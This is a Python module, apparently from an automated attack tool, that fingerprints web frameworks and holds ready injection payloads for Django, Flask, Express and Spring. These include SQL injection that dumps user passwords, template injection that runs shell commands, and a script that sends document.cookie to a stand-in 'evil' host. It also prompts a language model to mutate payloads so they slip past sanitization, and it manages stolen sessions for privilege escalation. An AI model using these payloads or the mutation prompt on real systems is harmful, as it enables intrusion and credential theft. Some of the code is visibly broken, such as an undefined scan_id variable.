"""Context-Aware Payload Mutation Engine.

Provides:
- Framework detection-based payload selection
- Stateful attack progression with session reuse
- Structured intel objects for cross-agent communication
"""

import asyncio
import re
import json
import time
import httpx
from dataclasses import dataclass, field
from typing import Optional
from enum import Enum

from engine.realtime_publisher import broadcast_event
from engine.llm_gateway import invoke_fast_model


class FrameworkType(Enum):
    DJANGO = "django"
    FLASK = "flask"
    EXPRESS = "express"
    SPRING = "spring"
    RAILS = "rails"
    LARAVEL = "laravel"
    DOTNET = "dotnet"
    NODE = "node"
    UNKNOWN = "unknown"


class AttackPhase(Enum):
    RECON = "recon"
    INITIAL_ACCESS = "initial_access"
    ESCALATION = "escalation"
    PERSISTENCE = "persistence"
    DATA_ACCESS = "data_access"
    EXFILTRATION = "exfiltration"


@dataclass
class DetectedFramework:
    framework: FrameworkType
    confidence: float
    version: Optional[str] = None
    indicators: list[str] = field(default_factory=list)


@dataclass
class SessionState:
    """Stateful session for attack progression."""

    session_id: str
    cookies: dict = field(default_factory=dict)
    tokens: dict = field(default_factory=dict)
    headers: dict = field(default_factory=dict)
    role: str = "anonymous"
    acquired_privileges: list[str] = field(default_factory=list)
    accessed_resources: list[str] = field(default_factory=list)


@dataclass
class IntelObject:
    """Structured intel for cross-agent communication."""

    intel_type: str
    source: str
    data: dict
    confidence: float = 1.0
    timestamp: float = field(default_factory=time.time)
    ttl: int = 300


# Framework fingerprints for detection
_FRAMEWORK_SIGNATURES = {
    FrameworkType.DJANGO: [
        "csrftoken",
        "__django",
        "csrftoken",
        "set-cookie",
        "sessionid",
    ],
    FrameworkType.FLASK: ["session", "flask", "set-cookie"],
    FrameworkType.EXPRESS: ["express", "x-powered-by", "express"],
    FrameworkType.SPRING: ["spring", "x-spring", "jsessionid"],
    FrameworkType.RAILS: ["_session_id", "rails", "actionpack"],
    FrameworkType.LARAVEL: ["laravel_session", "x-xsrf-token"],
    FrameworkType.DOTNET: ["asp.net", "x-aspnet", "x-aspnetmvc"],
}

# Framework-specific payloads
_FRAMEWORK_PAYLOADS = {
    FrameworkType.DJANGO: {
        "injection": [
            "1' OR '1'='1' UNION SELECT username,password FROM auth_user--",
            "{{request|attr('__class__')|attr('__mro__')|join(',')}}",
        ],
        "xss": [
            "{{request|attr('cookies')}}",
            "<script>document.location='//evil/?c='+document.cookie</script>",
        ],
    },
    FrameworkType.FLASK: {
        "injection": [
            "{{request|attr('__class__')}}",
            "{{config.items()}}",
        ],
        "xss": [
            "{{request.cookies|tojson}}",
            "{{''|attr('__class__')|attr('__subclasses__')()}}",
        ],
    },
    FrameworkType.EXPRESS: {
        "injection": [
            "'; return db.collection.find();//",
            "typeof global.process",
        ],
        "xss": [
            "<script>process.mainModule.require('child_process').execSync('id')</script>",
        ],
    },
    FrameworkType.SPRING: {
        "injection": [
            "T(java.lang.Runtime).getRuntime().exec('id')",
            "#{T(System).getProperty('user.dir')}",
        ],
        "xss": [
            "${T(java.lang.Runtime).getRuntime().exec('id')}",
        ],
    },
}


async def detect_framework(
    client: httpx.AsyncClient, target_url: str
) -> DetectedFramework:
    """Detect application framework from responses."""
    detected_indicators = []

    try:
        resp = await client.get(target_url, timeout=10)
        headers = {k.lower(): v for k, v in resp.headers.items()}
        body = resp.text.lower()
        set_cookie = headers.get("set-cookie", "")

        # Check headers
        for fw, signatures in _FRAMEWORK_SIGNATURES.items():
            for sig in signatures:
                if sig.lower() in headers.get("x-powered-by", "").lower():
                    detected_indicators.append(f"header:{sig}")
                if sig.lower() in set_cookie.lower():
                    detected_indicators.append(f"cookie:{sig}")
                if sig.lower() in body:
                    detected_indicators.append(f"body:{sig}")

        # Check for common framework markers
        if "__django" in set_cookie or "csrftoken" in set_cookie:
            confidence = 0.9
            return DetectedFramework(
                FrameworkType.DJANGO, confidence, indicators=detected_indicators
            )
        if "session" in set_cookie and "flask" in body:
            confidence = 0.85
            return DetectedFramework(
                FrameworkType.FLASK, confidence, indicators=detected_indicators
            )
        if "x-powered-by" in headers and "express" in headers["x-powered-by"].lower():
            confidence = 0.9
            return DetectedFramework(
                FrameworkType.EXPRESS, confidence, indicators=detected_indicators
            )
        if "jsessionid" in set_cookie:
            confidence = 0.85
            return DetectedFramework(
                FrameworkType.SPRING, confidence, indicators=detected_indicators
            )

    except Exception:
        pass

    return DetectedFramework(FrameworkType.UNKNOWN, 0.0)


def get_context_aware_payloads(framework: FrameworkType, attack_type: str) -> list[str]:
    """Get framework-specific payloads."""
    if framework in _FRAMEWORK_PAYLOADS:
        if attack_type in _FRAMEWORK_PAYLOADS[framework]:
            return _FRAMEWORK_PAYLOADS[framework][attack_type]
    return []


async def generate_mutated_payloads(
    base_payload: str, framework: FrameworkType, attack_type: str, count: int = 5
) -> list[str]:
    """Generate context-aware mutated payloads."""
    system = """You are a payload mutation engine. Generate mutated versions of a base payload.
Target different defense bypasses: encoding, whitespace variation, case variation, comment injection.
Return ONLY JSON: {"mutations": ["payload1", "payload2", ...]}"""

    framework_name = (
        framework.value if framework != FrameworkType.UNKNOWN else "generic"
    )
    prompt = f"""Mutate this {attack_type} payload for {framework_name} framework.
Base: {base_payload}
Generate {count} mutations that bypass different sanitization approaches."""

    try:
        raw = await asyncio.to_thread(invoke_fast_model, prompt, system)
        data = json.loads(raw)
        return data.get("mutations", [])[:count]
    except Exception:
        return [base_payload]


class SessionManager:
    """Manages stateful attack sessions."""

    def __init__(self):
        self.sessions: dict[str, SessionState] = {}

    async def create_session(self, scan_id: str) -> str:
        """Create a new attack session."""
        session_id = f"{scan_id}-{int(time.time() * 1000)}"
        self.sessions[session_id] = SessionState(session_id=session_id)
        return session_id

    async def acquire_auth(
        self, session_id: str, client: httpx.AsyncClient, login_url: str, creds: dict
    ) -> bool:
        """Attempt to acquire authenticated session."""
        if session_id not in self.sessions:
            return False

        try:
            resp = await client.post(login_url, json=creds, timeout=10)

            # Extract cookies
            cookies = {}
            for cookie in resp.headers.get_list("set-cookie"):
                parts = cookie.split("=", 1)
                if len(parts) == 2:
                    cookies[parts[0].strip()] = parts[1].split(";")[0].strip()

            # Extract tokens
            tokens = {}
            try:
                data = resp.json()
                for key in [
                    "token",
                    "access_token",
                    "jwt",
                    "session_token",
                    "auth_token",
                ]:
                    if key in data:
                        tokens[key] = data[key]
            except Exception:
                pass

            session = self.sessions[session_id]
            session.cookies = cookies
            session.tokens = tokens
            session.role = "authenticated"

            await broadcast_event(
                scan_id,
                "session_acquired",
                {
                    "session_id": session_id,
                    "role": session.role,
                },
                time.time() * 1000,
            )

            return True
        except Exception:
            return False

    async def escalate_privileges(
        self, session_id: str, client: httpx.AsyncClient, target_url: str
    ) -> bool:
        """Attempt to escalate session privileges."""
        if session_id not in self.sessions:
            return False

        session = self.sessions[session_id]

        # Build headers with current session
        headers = {"User-Agent": "Phantom-Security/2.0"}
        if session.cookies:
            cookie_str = "; ".join(f"{k}={v}" for k, v in session.cookies.items())
            headers["Cookie"] = cookie_str
        if session.tokens:
            token = session.tokens.get("token") or session.tokens.get(
                "access_token", ""
            )
            headers["Authorization"] = f"Bearer {token}"

        try:
            resp = await client.get(target_url, headers=headers, timeout=10)

            # Check for privilege escalation indicators
            body = resp.text.lower()
            if "admin" in body or "dashboard" in body or "administrator" in body:
                session.role = "admin"
                session.acquired_privileges.append("admin_access")

                await broadcast_event(
                    session_id.split("-")[0],
                    "privilege_escalated",
                    {
                        "session_id": session_id,
                        "new_role": session.role,
                    },
                    time.time() * 1000,
                )

                return True
        except Exception:
            pass

        return False

    def get_session(self, session_id: str) -> Optional[SessionState]:
        """Get session state."""
        return self.sessions.get(session_id)

    def build_session_headers(self, session_id: str) -> dict:
        """Build headers from session state."""
        if session_id not in self.sessions:
            return {"User-Agent": "Phantom-Security/2.0"}

        session = self.sessions[session_id]
        headers = {"User-Agent": "Phantom-Security/2.0"}

        if session.cookies:
            cookie_str = "; ".join(f"{k}={v}" for k, v in session.cookies.items())
            headers["Cookie"] = cookie_str

        if session.tokens:
            token = session.tokens.get("token") or session.tokens.get(
                "access_token", ""
            )
            if token:
                headers["Authorization"] = f"Bearer {token}"

        return headers


# Singleton
session_manager = SessionManager()


class AttackChainIntel:
    """Structured intel for exploit chaining."""

    def __init__(self):
        self.intel: list[IntelObject] = []

    async def publish(
        self, intel_type: str, source: str, data: dict, confidence: float = 1.0
    ):
        """Publish intelligence."""
        obj = IntelObject(
            intel_type=intel_type, source=source, data=data, confidence=confidence
        )
        self.intel.append(obj)

    def query(self, intel_type: str) -> list[IntelObject]:
        """Query intelligence by type."""
        return [i for i in self.intel if i.intel_type == intel_type]

    def get_latest(self, intel_type: str) -> Optional[IntelObject]:
        """Get most recent intel of a type."""
        matches = self.query(intel_type)
        if matches:
            matches.sort(key=lambda x: x.timestamp, reverse=True)
            return matches[0]
        return None


# Singleton
attack_intel = AttackChainIntel()
